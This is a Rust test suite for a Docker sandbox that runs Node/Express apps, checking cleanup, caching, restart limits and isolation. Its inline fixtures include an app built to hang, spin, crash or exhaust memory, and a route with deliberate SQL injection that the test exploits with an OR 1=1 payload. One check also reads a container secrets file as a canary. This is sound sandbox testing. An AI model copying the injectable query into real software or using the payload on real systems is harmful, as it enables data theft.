    let _alone = EVERYONE.write().await;
    let before = others().await;
    let run = start(&fixture("vuln-express"), "GET /debug").await;
    let id = run.id.clone();
    // As after a crash: the handle is gone, the containers are not.
    std::mem::forget(run.sandbox);
    assert!(!labelled(&id).await.is_empty());
    let other = start(&fixture("vuln-express"), "GET /debug").await;
    let removed = cleanup_orphans(&id).await.unwrap();
    assert!(
        !labelled(&other.id).await.is_empty(),
        "belongs to another instance"
    );
    destroy(&other.id).await.unwrap();
    assert!(removed >= 3, "{removed}");
    assert_eq!(labelled(&id).await, Vec::<String>::new());
    assert_eq!(others().await, before);
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn a_failing_test_leaves_nothing_behind() {
    let _shared = EVERYONE.read().await;
    let (sender, receiver) = tokio::sync::oneshot::channel();
    let failing = tokio::spawn(async move {
        let run = start(&fixture("vuln-express"), "GET /debug").await;
        sender.send(run.id.clone()).unwrap();
        panic!("a test assertion");
    });
    assert!(failing.await.unwrap_err().is_panic());
    let id = receiver.await.unwrap();
    assert_eq!(labelled(&id).await, Vec::<String>::new());
}

/// Keeps when each log line and state change happened.
#[derive(Default)]
struct Timeline(std::sync::Mutex<Vec<(std::time::Instant, String)>>);

impl EventSink for Timeline {
    fn emit(&self, kind: EventKind, data: Value) {
        let line = match kind {
            EventKind::Log => data["line"].as_str().unwrap_or_default().to_owned(),
            EventKind::Sandbox => format!("state {}", data["state"]),
            _ => return,
        };
        self.0
            .lock()
            .unwrap()
            .push((std::time::Instant::now(), line));
    }
}

/// Copies a fixture under a new package name, so that no app image of it exists yet.
fn unseen_copy(name: &str) -> tempfile::TempDir {
    fn copy(from: &Path, to: &Path) {
        std::fs::create_dir_all(to).unwrap();
        for entry in std::fs::read_dir(from).unwrap() {
            let entry = entry.unwrap();
            let target = to.join(entry.file_name());
            if entry.file_type().unwrap().is_dir() {
                if entry.file_name() != "node_modules" {
                    copy(&entry.path(), &target);
                }
            } else {
                std::fs::copy(entry.path(), target).unwrap();
            }
        }
    }
    let dir = tempfile::tempdir().unwrap();
    copy(&fixture(name), dir.path());
    let manifest = dir.path().join("package.json");
    let mut package: Value = serde_json::from_slice(&std::fs::read(&manifest).unwrap()).unwrap();
    package["name"] = new_id().into();
    std::fs::write(&manifest, package.to_string()).unwrap();
    dir
}

async fn timed_start(
    label: &str,
    root: &Path,
    endpoint: &str,
    owner: &str,
) -> (Duration, Vec<String>) {
    let id = new_id();
    let _cleanup = Cleanup(id.clone());
    let mut spec = spec(&id, root, endpoint);
    // Two runs of one project of one instance.
    spec.instance = owner.to_owned();
    spec.project = owner.to_owned();
    let sink = Arc::new(Timeline::default());
    let began = std::time::Instant::now();
    let _sandbox = Sandbox::start(spec, guard(), sink.clone()).await.unwrap();
    let took = began.elapsed();
    let lines = sink.0.lock().unwrap();
    println!("{label}: {:.1} s", took.as_secs_f64());
    for (at, line) in lines.iter() {
        println!("  {:6.2} {line}", (*at - began).as_secs_f64());
    }
    (took, lines.iter().map(|(_, line)| line.clone()).collect())
}

/// Run alone to measure: `-- --ignored --nocapture second_run`.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn a_second_run_skips_the_build() {
    let _shared = EVERYONE.read().await;
    for (name, endpoint) in [
        ("vuln-express", "GET /debug"),
        ("engine-ts-postgres", "GET /api/users/:id"),
    ] {
        let project = unseen_copy(name);
        let owner = new_id();
        let cold = format!("{name} cold");
        let (cold, first) = timed_start(&cold, project.path(), endpoint, &owner).await;
        let warm = format!("{name} warm");
        let (warm, second) = timed_start(&warm, project.path(), endpoint, &owner).await;
        // What the server does when the project is deleted. The cold run's image is the
        // one the warm run used, so there is exactly one.
        assert_eq!(remove_images(&owner, &owner).await.unwrap(), 1);
        assert_eq!(remove_images(&owner, &owner).await.unwrap(), 0);
        assert!(first.iter().any(|l| l.starts_with("Step 1/")), "{first:?}");
        assert!(!second.iter().any(|l| l.starts_with("Step ")), "{second:?}");
        assert!(
            second.iter().any(|l| l.contains("reusing the image")),
            "{second:?}"
        );
        assert!(warm < cold, "warm {warm:?}, cold {cold:?}");

        // Imported again after it was deleted: the packages are still installed.
        let again = format!("{name} after deletion");
        let (_, third) = timed_start(&again, project.path(), endpoint, &owner).await;
        assert_eq!(remove_images(&owner, &owner).await.unwrap(), 1);
        assert!(
            third.iter().any(|l| l.contains("not installing again")),
            "{third:?}"
        );
        assert!(
            !third.iter().any(|l| l.contains("npm install")),
            "{third:?}"
        );
    }
}

/// An app with one way of going wrong per route.
const HOSTILE: &str = r#"const express = require('express');
const app = express();
console.log('started-marker');
app.get('/ok', (req, res) => res.send('ok'));
app.get('/hang', () => {});
app.get('/trickle', (req, res) => setInterval(() => res.write('.'), 500));
app.get('/stream', (req, res) => {
  const chunk = 'x'.repeat(64 * 1024);
  const more = () => { while (!res.destroyed && res.write(chunk)) {} };
  res.on('drain', more);
  more();
});
app.get('/spin', () => { for (;;) {} });
app.get('/crash', () => { console.log('about-to-crash'); process.exit(3); });
app.get('/half', (req, res) => { res.write('part'); setTimeout(() => process.exit(4), 100); });
app.get('/late', (req, res) => { res.send('bye'); setTimeout(() => { throw new Error('later'); }, 100); });
app.get('/oom', () => { const held = []; for (;;) held.push(Buffer.alloc(64 * 1024 * 1024, 1)); });
app.listen(process.env.PORT);
"#;

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn a_bad_request_cannot_fail_every_later_one() {
    let _shared = EVERYONE.read().await;
    let dir = project(&[
        ("package.json", r#"{"dependencies":{"express":"^5.1.0"}}"#),
        ("server.js", HOSTILE),
    ]);
    let run = start(dir.path(), "GET /ok").await;
    let sandbox = &run.sandbox;
    let app = format!("proofcell-{}-app", run.id);
    let timed = async |path: &str| {
        let began = std::time::Instant::now();
        let result = sandbox.send(&request("GET", path, &[], None)).await;
        let took = began.elapsed();
        let shown = match &result {
            Ok(r) => format!(
                "{} {} bytes, truncated: {}",
                r.status,
                r.body.len(),
                r.truncated
            ),
            Err(e) => e.to_string().lines().next().unwrap_or_default().to_owned(),
        };
        println!("{path}: {:.1} s: {shown}", took.as_secs_f64());
        // Callers give up after ten seconds; an answer must come before that.
        assert!(took < Duration::from_secs(10), "{path} took {took:?}");
        result
    };
    let healthy = async || {
        let reply = timed("/ok")
            .await
            .unwrap_or_else(|e| panic!("not recovered: {e}"));
        assert_eq!(reply.body, "ok");
    };
    let restarts = || {
        run.sink
            .events()
            .iter()
            .filter(|(_, d)| {
                d["line"]
                    .as_str()
                    .is_some_and(|l| l.contains("restarting it"))
            })
            .count()
    };
    let unreachable = |result: Result<HttpResponse, TargetError>, text: &str| match result {
        Err(TargetError::Unreachable(why)) => assert!(why.contains(text), "{why}"),
        other => panic!("expected `{text}`, got {other:?}"),
    };

    // Slow or endless answers: bounded, and the app is left alone.
    assert!(matches!(timed("/hang").await, Err(TargetError::Timeout)));
    healthy().await;
    assert!(matches!(timed("/trickle").await, Err(TargetError::Timeout)));
    healthy().await;
    let stream = timed("/stream").await.unwrap();
    assert!(stream.truncated);
    assert_eq!(stream.body.len(), 256 * 1024);
    healthy().await;
    assert_eq!(restarts(), 0);
    let logs = sandbox.drain_logs().await;
    assert_eq!(logs, ["started-marker"], "no time stamps in the lines");

    // A blocked event loop: the request times out, the next one finds a fresh app.
    assert!(matches!(timed("/spin").await, Err(TargetError::Timeout)));
    healthy().await;
    assert_eq!(restarts(), 1);

    unreachable(
        timed("/crash").await,
        "exit code 3 while handling this request",
    );
    let logs = sandbox.drain_logs().await;
    assert!(logs.contains(&"about-to-crash".to_owned()), "{logs:?}");
    healthy().await;
    assert_eq!(restarts(), 2);
    // Only what the new run wrote, and the canary is back.
    let logs = sandbox.drain_logs().await;
    assert_eq!(logs, ["started-marker"]);
    let file = exec(&app, &["cat", "/run/secrets/app_secret"]).await;
    let canary = sandbox
        .canaries()
        .into_iter()
        .find(|c| c.kind == CanaryKind::File)
        .unwrap();
    assert_eq!(file.trim(), canary.value);

    unreachable(timed("/half").await, "exit code 4");
    healthy().await;
    assert_eq!(timed("/late").await.unwrap().body, "bye");
    tokio::time::sleep(Duration::from_secs(1)).await;
    healthy().await;
    unreachable(timed("/oom").await, "while handling this request");
    healthy().await;
    assert_eq!(restarts(), 5);

    // Restarts are limited, and then the error says so instead of looking like a reply.
    for _ in 0..5 {
        unreachable(timed("/crash").await, "exit code 3");
        healthy().await;
    }
    unreachable(timed("/crash").await, "exit code 3");
    unreachable(timed("/ok").await, "restarted too often");
    destroy(&run.id).await.unwrap();
    assert_eq!(labelled(&run.id).await, Vec::<String>::new());
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn a_restart_does_not_extend_the_lifetime() {
    let _shared = EVERYONE.read().await;
    let dir = project(&[
        ("package.json", r#"{"dependencies":{"express":"^5.1.0"}}"#),
        ("server.js", HOSTILE),
    ]);
    let id = new_id();
    let _cleanup = Cleanup(id.clone());
    let limits = Limits {
        lifetime: Duration::from_secs(25),
        ..Limits::default()
    };
    let sandbox = Sandbox::start_with_limits(
        spec(&id, dir.path(), "GET /ok"),
        guard(),
        Arc::new(MemorySink::default()),
        limits,
    )
    .await
    .unwrap();
    tokio::time::sleep(Duration::from_secs(10)).await;
    assert!(
        sandbox
            .send(&request("GET", "/crash", &[], None))
            .await
            .is_err()
    );
    assert_eq!(get(&sandbox, "/ok").await.body, "ok");
    // Ten seconds after a fresh lifetime would still have left it running.
    tokio::time::sleep(Duration::from_secs(19)).await;
    let state = docker()
        .inspect_container(
            &format!("proofcell-{id}-app"),
            None::<InspectContainerOptions>,
        )
        .await
        .unwrap()
        .state
        .unwrap();
    assert_eq!(state.running, Some(false), "{state:?}");
    let late = sandbox.send(&request("GET", "/ok", &[], None)).await;
    assert!(matches!(late, Err(TargetError::Unreachable(_))), "{late:?}");
}

/// Starts a fixture the way the server does, for one of its endpoints.
async fn start_fixture(name: &str, endpoint: &str) -> Run {
    start(&fixture(name), endpoint).await
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn an_esm_app_with_controllers_and_mongo_answers() {
    let _shared = EVERYONE.read().await;
    let root = fixture("engine-esm-layers");
    let config: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(root.join("proofcell.json")).unwrap())
            .unwrap();
    let token = |i: usize| {
        config["identities"][i]["headers"]["authorization"]
            .as_str()
            .unwrap()
            .to_owned()
    };
    let (user, admin) = (token(1), token(2));
    let run = start_fixture("engine-esm-layers", "DELETE /api/v1/books/:id").await;
    let sandbox = &run.sandbox;

    let book = get(sandbox, "/api/v1/books/1").await;
    assert_eq!(book.status, 200, "{}", book.body);
    assert!(book.body.contains("Dune"), "{}", book.body);
    let found = get(sandbox, "/api/v1/books?q=emm").await;
    assert!(found.body.contains("Emma"), "{}", found.body);

    let delete = async |token: &str| {
        sandbox
            .send(&request(
                "DELETE",
                "/api/v1/books/2",
                &[("authorization", token)],
                None,
            ))
            .await
            .unwrap()
            .status
    };
    assert_eq!(delete("Bearer nonsense").await, 401);
    assert_eq!(delete(&user).await, 403);
    assert_eq!(delete(&admin).await, 204);
    assert_eq!(get(sandbox, "/api/v1/books/2").await.status, 404);
    // The other router was replaced by an empty one.
    assert_eq!(get(sandbox, "/api/v1/authors").await.status, 404);
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn typescript_with_path_aliases_runs_on_tsx() {
    let _shared = EVERYONE.read().await;
    let run = start_fixture("engine-ts-aliases", "POST /users").await;
    let sandbox = &run.sandbox;
    let post = async |body: &str| {
        sandbox
            .send(&request(
                "POST",
                "/users",
                &[("content-type", "application/json")],
                Some(body),
            ))
            .await
            .unwrap()
    };
    let created = post(r#"{"id":"7","name":"Ada"}"#).await;
    assert_eq!(created.status, 201, "{}", created.body);
    let refused = post(r#"{"id":"seven","name":""}"#).await;
    assert_eq!(refused.status, 422, "{}", refused.body);
    let user = get(sandbox, "/users/7").await;
    assert!(
        user.body.contains("\"greeting\":\"hello\""),
        "{}",
        user.body
    );
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn an_app_missing_its_queue_and_payment_provider_still_runs() {
    let _shared = EVERYONE.read().await;
    let run = start_fixture("engine-missing-service", "POST /orders").await;
    let sandbox = &run.sandbox;
    let post = async |path: &str, body: &str| {
        sandbox
            .send(&request(
                "POST",
                path,
                &[("content-type", "application/json")],
                Some(body),
            ))
            .await
            .unwrap()
    };
    assert_eq!(get(sandbox, "/orders/1").await.status, 200);
    let order = post("/orders", r#"{"total":5}"#).await;
    assert_eq!(order.status, 503, "{}", order.body);
    let paid = post("/orders/1/pay", r#"{"card":"4242"}"#).await;
    assert_eq!(paid.status, 502, "{}", paid.body);
    // The logs say why, so it does not look like a fault in the app.
    let logs = sandbox.drain_logs().await.join("\n");
    assert!(logs.contains("queue unavailable"), "{logs}");
    // The name cannot even be looked up: there is no way out of the sandbox.
    assert!(logs.contains("payment failed: EAI_AGAIN"), "{logs}");
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn refused_dependencies_do_not_stop_the_build() {
    let _shared = EVERYONE.read().await;
    let dir = project(&[
        (
            "package.json",
            r#"{"dependencies":{"express":"^5.1.0","gitdep":"git+https://x.invalid/a.git",
                "urldep":"https://x.invalid/a.tgz","filedep":"file:../elsewhere"},
                "overrides":{"qs":"github:nobody/qs"}}"#,
        ),
        (
            "server.js",
            "const express = require('express');\nconst app = express();\n\
             const have = (name) => { try { require(name); return true; } catch { return false; } };\n\
             app.get('/have', (req, res) => res.json(['gitdep', 'urldep', 'filedep'].filter(have)));\n\
             app.listen(3000);\n",
        ),
    ]);
    let run = start(dir.path(), "GET /have").await;
    assert_eq!(get(&run.sandbox, "/have").await.body, "[]");
    let log = format!("{:?}", run.sink.events());
    for name in ["gitdep", "urldep", "filedep"] {
        assert!(
            log.contains(&format!("refused {name}, which is not installed")),
            "{log}"
        );
    }
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn a_pnpm_lockfile_decides_the_versions_that_are_installed() {
    let _shared = EVERYONE.read().await;
    let run = start(&fixture("engine-pnpm"), "GET /version").await;
    // The range in package.json allows newer 4.x releases, which npm alone would take.
    let body = get(&run.sandbox, "/version").await.body;
    assert_eq!(body, r#"{"express":"4.18.2","minute":60000}"#);
}

/// Why an app that never opens its port was given up on, when given `seconds` to do it.
async fn start_failure(server: &str, seconds: u64) -> String {
    let dir = project(&[
        ("package.json", r#"{"dependencies":{"express":"^5.1.0"}}"#),
        ("server.js", server),
    ]);
    let id = new_id();
    let _cleanup = Cleanup(id.clone());
    let limits = Limits {
        startup: Duration::from_secs(seconds),
        ..Limits::default()
    };
    let sink = Arc::new(MemorySink::default());
    let spec = spec(&id, dir.path(), "GET /x");
    let error = Sandbox::start_with_limits(spec, guard(), sink, limits)
        .await
        .err()
        .expect("must fail");
    assert_eq!(labelled(&id).await, Vec::<String>::new());
    format!("{error:#}")
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn an_app_that_never_opens_its_port_is_said_to_be_waiting_working_or_elsewhere() {
    let _shared = EVERYONE.read().await;
    const APP: &str =
        "const app = require('express')();\napp.get('/x', (req, res) => res.end());\n";
    let waiting = start_failure(&format!("{APP}setInterval(() => {{}}, 1000);"), 8).await;
    assert!(waiting.contains("still running after 8 s"), "{waiting}");
    assert!(waiting.contains("It was doing nothing"), "{waiting}");
    let working = start_failure(
        &format!("{APP}setTimeout(() => {{ for (;;) {{}} }}, 100);"),
        8,
    )
    .await;
    assert!(working.contains("It was still working"), "{working}");
    let elsewhere = format!("{APP}require('net').createServer().listen(8443, '0.0.0.0');");
    let elsewhere = start_failure(&elsewhere, 8).await;
    assert!(
        elsewhere.contains("listens on port 8443 instead"),
        "{elsewhere}"
    );
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn an_app_that_is_slow_to_start_is_waited_for() {
    let _shared = EVERYONE.read().await;
    // Listens after 45 seconds.
    let run = start(&fixture("try-slow-start"), "GET /v1/item/:id").await;
    assert_eq!(get(&run.sandbox, "/v1/item/7").await.status, 200);
    let log = format!("{:?}", run.sink.events());
    assert!(log.contains("waiting up to 90 s"), "{log}");
    // Said four seconds in, so it may not claim what only the end can tell.
    assert!(log.contains("has not listened yet"), "{log}");
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn the_kill_switch_ends_the_wait_for_an_app() {
    let _shared = EVERYONE.read().await;
    let dir = project(&[
        ("package.json", r#"{"dependencies":{"express":"^5.1.0"}}"#),
        (
            "server.js",
            "const app = require('express')();\napp.get('/x', (req, res) => res.end());\n\
             console.log('waiting-4711');\nsetInterval(() => {}, 1000);",
        ),
    ]);
    let id = new_id();
    let _cleanup = Cleanup(id.clone());
    let sink = Arc::new(MemorySink::default());
    let guard = guard();
    let spec = spec(&id, dir.path(), "GET /x");
    let starting = tokio::spawn(Sandbox::start(spec, guard.clone(), sink.clone()));
    while !format!("{:?}", sink.events()).contains("waiting-4711") {
        assert!(!starting.is_finished(), "it ended before the app ran");
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    let killed = std::time::Instant::now();
    guard.engage_kill_switch();
    let error = starting.await.unwrap().err().expect("must fail");
    assert!(
        killed.elapsed() < Duration::from_secs(20),
        "{:?}",
        killed.elapsed()
    );
    assert!(format!("{error:#}").contains("kill switch"), "{error:#}");
    assert_eq!(labelled(&id).await, Vec::<String>::new());
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn made_up_environment_values_are_named() {
    let _shared = EVERYONE.read().await;
    // Reads two variables the user sets nowhere, one that proofcell.json sets, and some
    // that the system, Node or Proofcell itself decides.
    let dir = project(&[
        ("package.json", r#"{"dependencies":{"express":"^5.1.0"}}"#),
        ("proofcell.json", r#"{"env":{"REGION":"here"}}"#),
        (
            "server.js",
            "const app = require('express')();\n\
             const { API_BASE_URL, API_TOKEN, REGION } = process.env;\n\
             app.get('/x', (req, res) => res.json({ host: new URL(API_BASE_URL).host }));\n\
             if (!API_TOKEN || !REGION) process.exit(1);\n\
             const { HOME, PATH, NODE_OPTIONS, NODE_ENV } = process.env;\n\
             const made = [HOME, PATH, NODE_OPTIONS].some((v) => /pc-fake/.test(v));\n\
             if (made || NODE_ENV !== 'development') process.exit(1);\n\
             app.listen(3000);",
        ),
    ]);
    let run = start(dir.path(), "GET /x").await;
    assert_eq!(get(&run.sandbox, "/x").await.status, 200);
    let log = format!("{:?}", run.sink.events());
    assert!(
        log.contains("made-up values for API_BASE_URL, API_TOKEN."),
        "{log}"
    );
    // Listed with the stand-ins, too.
    assert!(log.contains("environment: made-up values"), "{log}");
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn an_app_that_stops_at_start_is_told_which_values_were_made_up() {
    let _shared = EVERYONE.read().await;
    let dir = project(&[
        ("package.json", r#"{"dependencies":{"express":"^5.1.0"}}"#),
        (
            "server.js",
            "const app = require('express')();\napp.get('/x', (req, res) => res.end());\n\
             if (!/^sk_/.test(process.env.PAYMENT_KEY)) throw new Error('bad key');\n\
             app.listen(3000);",
        ),
    ]);
    let id = new_id();
    let _cleanup = Cleanup(id.clone());
    let sink = Arc::new(MemorySink::default());
    let error = Sandbox::start(spec(&id, dir.path(), "GET /x"), guard(), sink)
        .await
        .err()
        .expect("must fail");
    let error = format!("{error:#}");
    assert!(error.contains("bad key"), "{error}");
    assert!(error.contains("made-up values for PAYMENT_KEY."), "{error}");
}

/// Every database container of a running sandbox is read-only outside its tmpfs mounts.
async fn assert_services_cannot_fill_the_disk(run: &str, roles: &[&str]) {
    for role in roles {
        let name = format!("proofcell-{run}-{role}");
        let inspected = docker()
            .inspect_container(&name, None::<InspectContainerOptions>)
            .await
            .unwrap();
        let host = inspected.host_config.unwrap();
        assert_eq!(host.readonly_rootfs, Some(true), "{role}");
        let tmpfs = host.tmpfs.unwrap();
        assert!(
            tmpfs.values().all(|o| o.contains("size=")),
            "{role}: {tmpfs:?}"
        );
        // A volume would be a folder on the disk with no limit.
        let volumes = inspected.mounts.unwrap_or_default();
        assert!(
            volumes.iter().all(|m| m.typ.as_deref() != Some("volume")),
            "{role}: {volumes:?}"
        );
        for path in ["/x", "/usr/local/x", "/etc/x", "/var/x"] {
            let out = exec(
                &name,
                &["sh", "-c", &format!("touch {path} 2>/dev/null; echo $?")],
            )
            .await;
            assert_eq!(out.trim(), "1", "{role} can write {path}");
        }
    }
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn sqlite3_and_sequelize_run_on_the_stand_in() {
    let _shared = EVERYONE.read().await;
    let dir = project(&[
        (
            "package.json",
            r#"{"dependencies":{"express":"^5","sequelize":"^6","sqlite3":"^5"}}"#,
        ),
        (
            "server.js",
            r#"
            const express = require('express');
            const { Sequelize, DataTypes } = require('sequelize');
            const sqlite3 = require('sqlite3').verbose();
            const db = new Sequelize({ dialect: 'sqlite', storage: '/tmp/shop.sqlite', logging: false,
              transactionType: 'IMMEDIATE' });
            const User = db.define('User', {
              email: { type: DataTypes.STRING, unique: true },
              admin: DataTypes.BOOLEAN,
            });
            const app = express();
            app.get('/check', async (req, res) => {
              try {
                const made = await User.create({ email: 'a@x', admin: true });
                let duplicate = 'none';
                try { await User.create({ email: 'a@x' }); } catch (e) { duplicate = e.name; }
                await db.transaction(async (t) => {
                  await User.create({ email: 'b@x' }, { transaction: t });
                  await User.update({ admin: false }, { where: { email: 'b@x' }, transaction: t });
                });
                const found = await User.findAll({ order: [['id', 'ASC']] });
                const [rows] = await db.query('SELECT email FROM Users WHERE id = $id', { bind: { id: made.id } });
                res.json({ id: made.id, duplicate, rows, users: found.map((u) => [u.id, u.email, u.admin]) });
              } catch (e) { res.status(500).send(String(e.stack)); }
            });
            app.get('/search', async (req, res) => {
              try {
                const [rows] = await db.query(`SELECT email FROM Users WHERE email LIKE '%${req.query.q}%'`);
                res.json(rows);
              } catch (e) { res.status(500).json({ name: e.name, message: e.message, code: e.parent.code }); }
            });
            app.get('/version', (req, res) => new sqlite3.Database(':memory:')
              .get('SELECT 1 AS one', (error, row) => res.json({ row, version: require('sqlite3/package.json').version })));
            db.sync({ force: true }).then(() => app.listen(3000));
            "#,
        ),
    ]);
    let run = start(dir.path(), "GET /check").await;
    let sandbox = &run.sandbox;
    let checked = get(sandbox, "/check").await;
    assert_eq!(checked.status, 200, "{}", checked.body);
    let body: Value = serde_json::from_str(&checked.body).unwrap();
    assert_eq!(
        body["duplicate"], "SequelizeUniqueConstraintError",
        "{body}"
    );
    assert_eq!(body["rows"][0]["email"], "a@x", "{body}");
    assert_eq!(body["users"].as_array().unwrap().len(), 2, "{body}");
    assert_eq!(body["users"][0][2], true, "{body}");

    let broken = get(sandbox, "/search?q=%27").await;
    assert_eq!(broken.status, 500, "{}", broken.body);
    assert!(
        broken.body.contains("SequelizeDatabaseError"),
        "{}",
        broken.body
    );
    assert!(
        broken.body.contains("SQLITE_ERROR: unrecognized token"),
        "{}",
        broken.body
    );
    // Real SQL: the condition is taken apart by what was typed in.
    let every = get(sandbox, "/search?q=nothing%27%20OR%201%3D1--").await;
    assert_eq!(every.body.matches("@x").count(), 2, "{}", every.body);

    let version = get(sandbox, "/version").await;
    assert!(
        version.body.contains("proofcell-standin"),
        "{}",
        version.body
    );
    let events = run.sink.events();
    let ready = events
        .iter()
        .rev()
        .find(|(kind, _)| *kind == EventKind::Sandbox)
        .map(|(_, data)| data["mocked"].to_string())
        .unwrap_or_default();
    assert!(ready.contains("sqlite3: not the real package"), "{ready}");
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn a_package_that_needs_an_install_script_is_named() {
    let _shared = EVERYONE.read().await;
    let dir = project(&[
        (
            "package.json",
            r#"{"dependencies":{"express":"^5","bcrypt":"5.1.1"}}"#,
        ),
        (
            "package-lock.json",
            r#"{"lockfileVersion":3,"requires":true,"packages":{
                "":{"dependencies":{"express":"^5","bcrypt":"5.1.1"}},
                "node_modules/express":{"version":"5.1.0",
                  "resolved":"https://registry.npmjs.org/express/-/express-5.1.0.tgz"},
                "node_modules/bcrypt":{"version":"5.1.1",
                  "resolved":"https://registry.npmjs.org/bcrypt/-/bcrypt-5.1.1.tgz",
                  "hasInstallScript":true,
                  "dependencies":{"@mapbox/node-pre-gyp":"^1.0.11","node-addon-api":"^5.0.0"}}}}"#,
        ),
        (
            "server.js",
            "const bcrypt = require('bcrypt'); const app = require('express')();
             app.get('/h', (req, res) => res.send(bcrypt.hashSync('a', 4))); app.listen(3000);",
        ),
    ]);
    let id = new_id();
    let _cleanup = Cleanup(id.clone());
    let started = Sandbox::start(
        spec(&id, dir.path(), "GET /h"),
        guard(),
        Arc::new(MemorySink::default()),
    )
    .await;
    let message = format!("{:#}", started.err().expect("it cannot start"));
    assert!(
        message.contains("without bcrypt, which needs an install script"),
        "{message}"
    );
    assert!(!message.contains("    at "), "{message}");
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker"]
async fn an_app_that_was_never_built_starts_with_placeholders() {
    let _shared = EVERYONE.read().await;
    let server = "const fs = require('node:fs'); const { join } = require('node:path');
        fs.accessSync(join(__dirname, 'dist', 'index.html'));
        const app = require('express')();
        app.get('/size', (req, res) => res.send(String(fs.statSync('dist/index.html').size)));
        app.get('/config', (req, res) => res.json(JSON.parse(fs.readFileSync('dist/config.json', 'utf8'))));
        app.get('/report', (req, res) => {
          try { res.send(fs.readFileSync('dist/report.html', 'utf8')); }
          catch (error) { console.log(error.message); res.status(500).end(); }
        });
        app.listen(3000);";
    let dir = project(&[
        ("package.json", r#"{"dependencies":{"express":"^5"}}"#),
        ("server.js", server),
    ]);
    let id = new_id();
    let _cleanup = Cleanup(id.clone());
    let started = Sandbox::start(
        spec(&id, dir.path(), "GET /size"),
        guard(),
        Arc::new(MemorySink::default()),
    )
    .await;
    let message = format!("{:#}", started.err().expect("it cannot start"));
    for expected in ["not in the sandbox: dist/index.html.", "\"placeholders\""] {
        assert!(message.contains(expected), "{message}");
    }

    let settings = r#"{"placeholders":["dist/index.html","dist/config.json"]}"#;
    std::fs::write(dir.path().join("proofcell.json"), settings).unwrap();
    let run = start(dir.path(), "GET /size").await;
    assert_eq!(get(&run.sandbox, "/size").await.body, "0");
    // A stand-in that is read as JSON has to be JSON.
    assert_eq!(get(&run.sandbox, "/config").await.body, "{}");
    // A file that is missed while the app runs is named in the log.
    assert_eq!(get(&run.sandbox, "/report").await.status, 500);
    run.sandbox.drain_logs().await;
    assert!(
        run.sink.events().iter().any(|(kind, data)| {
            *kind == EventKind::Log
                && data["line"].as_str().is_some_and(|line| {
                    line.starts_with("the app looked for dist/report.html, which is not")
                })
        }),
        "no line about the missing file"
    );
    let events = run.sink.events();
    let (_, ready) = events
        .iter()
        .rfind(|(kind, _)| *kind == EventKind::Sandbox)
        .unwrap();
    let mocked = ready["mocked"].to_string();
    for said in [
        "dist/index.html: an empty file",
        "dist/config.json: an empty JSON object",
    ] {
        assert!(mocked.contains(said), "{mocked}");
    }
    assert!(!dir.path().join("dist").exists(), "the project was changed");
}
